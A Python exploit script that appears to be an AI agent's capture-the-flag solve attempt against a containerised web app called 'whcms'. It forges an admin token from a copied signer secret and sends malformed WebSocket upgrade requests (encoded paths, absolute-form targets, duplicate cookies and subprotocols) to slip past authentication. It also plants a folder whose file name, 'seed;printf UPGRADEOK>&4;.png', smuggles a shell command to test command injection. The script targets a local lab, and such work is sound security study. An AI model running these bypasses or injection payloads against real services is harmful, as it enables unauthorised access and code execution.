#!/usr/bin/env python3
import base64
import http.client
import json
import os
from pathlib import Path
from urllib.parse import quote
import shutil
import socket
import sqlite3
import struct
import subprocess
import time


ATT = Path(__file__).resolve().parent
CHAL = ATT.parents[1]
OUT = ATT / "websocket_upgrade_malformed_probe"
RUNTIME = OUT / "runtime"
SOCKDIR = OUT / "sock"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex05-ws-upgrade-malformed"
WEB_PORT = 18136
KNOWN_READER_HASH = "c060a96bb165008e8cc72c309ab4359e3f3e2951d460250fe1c4e34c74bf998f"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def reset_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCKDIR.mkdir(parents=True, exist_ok=True)
    src = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(src / rel, RUNTIME / rel)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    db.execute("update users set password_hash=? where username='reader'", (KNOWN_READER_HASH,))
    db.commit()
    db.close()
    seeded = RUNTIME / "uploads" / "whale" / "seed;printf UPGRADEOK>&4;.png"
    seeded.mkdir(parents=True, exist_ok=True)
    (seeded / "tiny.png").write_bytes(
        bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
            "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
        )
    )
    for p in OUT.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def http_request(method, path, headers=None, body=b""):
    conn = http.client.HTTPConnection("127.0.0.1", WEB_PORT, timeout=5)
    conn.request(method, path, body=body, headers=headers or {})
    resp = conn.getresponse()
    data = resp.read()
    out = {"status": resp.status, "headers": {k.lower(): v for k, v in resp.getheaders()}, "body": data.decode("utf-8", "replace")}
    conn.close()
    return out


def start_container():
    run(["docker", "rm", "-f", NAME])
    base = "/work/solve/attempt-codex-05/websocket_upgrade_malformed_probe"
    sh = f"""
set -eu
cp /work/solve/attempt-codex-03/whws_inner/whws_inner.elf /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f {base}/sock/whws.sock
gosu whcms /app/bin/whcms-signer > {base}/signer.stdout 2> {base}/signer.stderr &
PUBLIC_KEY_PATH=/app/config/uov_public.bin WS_SOCKET_PATH={base}/sock/whws.sock gosu whcms /tmp/whws_inner > {base}/inner.stdout 2> {base}/inner.stderr &
for i in $(seq 1 100); do [ -S {base}/sock/whws.sock ] && break; sleep 0.1; done
WS_SOCKET_PATH={base}/sock/whws.sock gosu whcms /app/bin/whcms-web
""".strip()
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "-p", f"127.0.0.1:{WEB_PORT}:3000",
        "-v", f"{CHAL}:/work",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint", "/bin/bash",
        IMAGE, "-lc", sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    for _ in range(120):
        if proc.poll() is not None:
            raise RuntimeError("container exited before web ready")
        try:
            if http_request("GET", "/")["status"] in (200, 302):
                return proc
        except Exception:
            pass
        time.sleep(0.25)
    raise RuntimeError("web not ready")


def signer_token(username, role):
    secret = (RUNTIME / "run" / "signer_secret").read_text().strip()
    body = json.dumps({"username": username, "role": role}, separators=(",", ":")).encode()
    req = (
        b"POST /sign-token HTTP/1.1\r\nHost: 127.0.0.1:9100\r\nContent-Type: application/json\r\n"
        + f"Content-Length: {len(body)}\r\n".encode()
        + f"x-whcms-internal: {secret}\r\n".encode()
        + b"Connection: close\r\n\r\n"
        + body
    )
    sh = "cat >/tmp/codex_req; exec 3<>/dev/tcp/127.0.0.1/9100; cat /tmp/codex_req >&3; cat <&3"
    for _ in range(50):
        got = subprocess.run(["docker", "exec", "-i", NAME, "/bin/bash", "-lc", sh], input=req, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=8)
        raw = got.stdout.decode("utf-8", "replace")
        if raw.startswith("HTTP/") and "\r\n\r\n" in raw:
            return json.loads(raw.partition("\r\n\r\n")[2])["token"]
        time.sleep(0.2)
    raise RuntimeError("signer did not respond")


def ws_frame(payload):
    data = payload.encode()
    key = os.urandom(4)
    if len(data) < 126:
        hdr = b"\x81" + bytes([0x80 | len(data)])
    else:
        hdr = b"\x81" + bytes([0x80 | 126]) + struct.pack("!H", len(data))
    return hdr + key + bytes(b ^ key[i % 4] for i, b in enumerate(data))


def ws_recv(sock, timeout=1):
    sock.settimeout(timeout)
    try:
        h = sock.recv(2)
        if len(h) < 2:
            return None
        b1, b2 = h
        n = b2 & 0x7F
        if n == 126:
            n = struct.unpack("!H", sock.recv(2))[0]
        elif n == 127:
            n = struct.unpack("!Q", sock.recv(8))[0]
        mask = sock.recv(4) if (b2 & 0x80) else b""
        data = b""
        while len(data) < n:
            chunk = sock.recv(n - len(data))
            if not chunk:
                break
            data += chunk
        if mask:
            data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        return {"opcode": b1, "payload": data.decode("utf-8", "replace")}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e)}


def raw_ws_case(label, request_target, extra_headers, omit_headers=()):
    key = base64.b64encode(os.urandom(16)).decode()
    lines = [
        f"GET {request_target} HTTP/1.1",
        f"Host: 127.0.0.1:{WEB_PORT}",
        "Upgrade: websocket",
        "Connection: Upgrade",
        f"Sec-WebSocket-Key: {key}",
        "Sec-WebSocket-Version: 13",
    ]
    lines = [line for line in lines if not any(line.lower().startswith(h.lower() + ":") for h in omit_headers)]
    lines.extend(extra_headers)
    rec = {"label": label, "request_target": request_target, "extra_headers": extra_headers, "frames": []}
    sock = socket.create_connection(("127.0.0.1", WEB_PORT), timeout=5)
    try:
        sock.sendall(("\r\n".join(lines) + "\r\n\r\n").encode("iso-8859-1", "replace"))
        hs = b""
        while b"\r\n\r\n" not in hs and len(hs) < 8192:
            chunk = sock.recv(1024)
            if not chunk:
                break
            hs += chunk
        rec["handshake"] = hs.decode("iso-8859-1", "replace")
        first = rec["handshake"].splitlines()[0] if rec["handshake"].splitlines() else ""
        rec["upgraded"] = first.endswith("101 Switching Protocols")
        if rec["upgraded"]:
            process = '{"type":"process","name":"seed;printf UPGRADEOK>&4;.png"}'
            sock.sendall(ws_frame(process))
            rec["frames"].append({"send": process})
            for _ in range(4):
                fr = ws_recv(sock)
                rec["frames"].append({"recv": fr})
                payload = (fr or {}).get("payload", "") if isinstance(fr, dict) else ""
                if "UPGRADEOK" in payload or "process" in payload or "not allowed" in payload or (fr or {}).get("error") == "TimeoutError":
                    break
    finally:
        sock.close()
    return rec


def main():
    reset_runtime()
    proc = None
    result = {"cases": []}
    try:
        proc = start_container()
        whale_admin = signer_token("whale", "admin")
        reader_member = signer_token("reader", "member")
        login = http_request("GET", "/login?username=reader&password=readerpw")
        sid = login["headers"].get("set-cookie", "").split(";", 1)[0]
        q_admin = quote(whale_admin, safe="")
        q_reader = quote(reader_member, safe="")
        cases = [
            ("absolute_form_admin_query", f"http://127.0.0.1:{WEB_PORT}/ws?token={q_admin}", []),
            ("scheme_relative_admin_query", f"//127.0.0.1:{WEB_PORT}/ws?token={q_admin}", []),
            ("encoded_ws_admin_query", f"/%77s?token={q_admin}", []),
            ("double_slash_ws_admin_query", f"//ws?token={q_admin}", []),
            ("dot_segment_ws_admin_query", f"/x/../ws?token={q_admin}", []),
            ("encoded_question_token", f"/ws%3ftoken={q_admin}", []),
            ("semicolon_token_path", f"/ws;token={q_admin}", []),
            ("duplicate_subprotocol_admin_first", "/ws", [f"Sec-WebSocket-Protocol: {whale_admin}", "Sec-WebSocket-Protocol: chat"]),
            ("duplicate_subprotocol_admin_second", "/ws", ["Sec-WebSocket-Protocol: chat", f"Sec-WebSocket-Protocol: {whale_admin}"]),
            ("duplicate_cookie_token_sid", "/ws", [f"Cookie: token={whale_admin}", f"Cookie: {sid}"]),
            ("duplicate_cookie_sid_token", "/ws", [f"Cookie: {sid}", f"Cookie: token={whale_admin}"]),
            ("authorization_and_query_reader", f"/ws?token={q_reader}", [f"Authorization: Bearer {whale_admin}"]),
            ("connection_keepalive_upgrade", f"/ws?token={q_admin}", ["Connection: keep-alive, Upgrade"]),
            ("lowercase_upgrade_headers", f"/ws?token={q_admin}", ["upgrade: websocket", "connection: upgrade"], ("Upgrade", "Connection")),
        ]
        for label, target, headers, *omit in cases:
            result["cases"].append(raw_ws_case(label, target, headers, omit[0] if omit else ()))
            (OUT / "partial.json").write_text(json.dumps(result, indent=2) + "\n")
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()
    (OUT / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    def payloads(c):
        return [((f.get("recv") or {}).get("payload", "")) for f in c.get("frames", []) if isinstance(f.get("recv"), dict)]
    summary = {
        "case_count": len(result["cases"]),
        "upgraded": [c["label"] for c in result["cases"] if c.get("upgraded")],
        "process_ok": [c["label"] for c in result["cases"] if any("UPGRADEOK" in p or '"process","ok":true' in p for p in payloads(c))],
        "not_allowed": [c["label"] for c in result["cases"] if any("not allowed" in p for p in payloads(c))],
        "handshake_statuses": {c["label"]: (c.get("handshake", "").splitlines() or [""])[0] for c in result["cases"]},
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
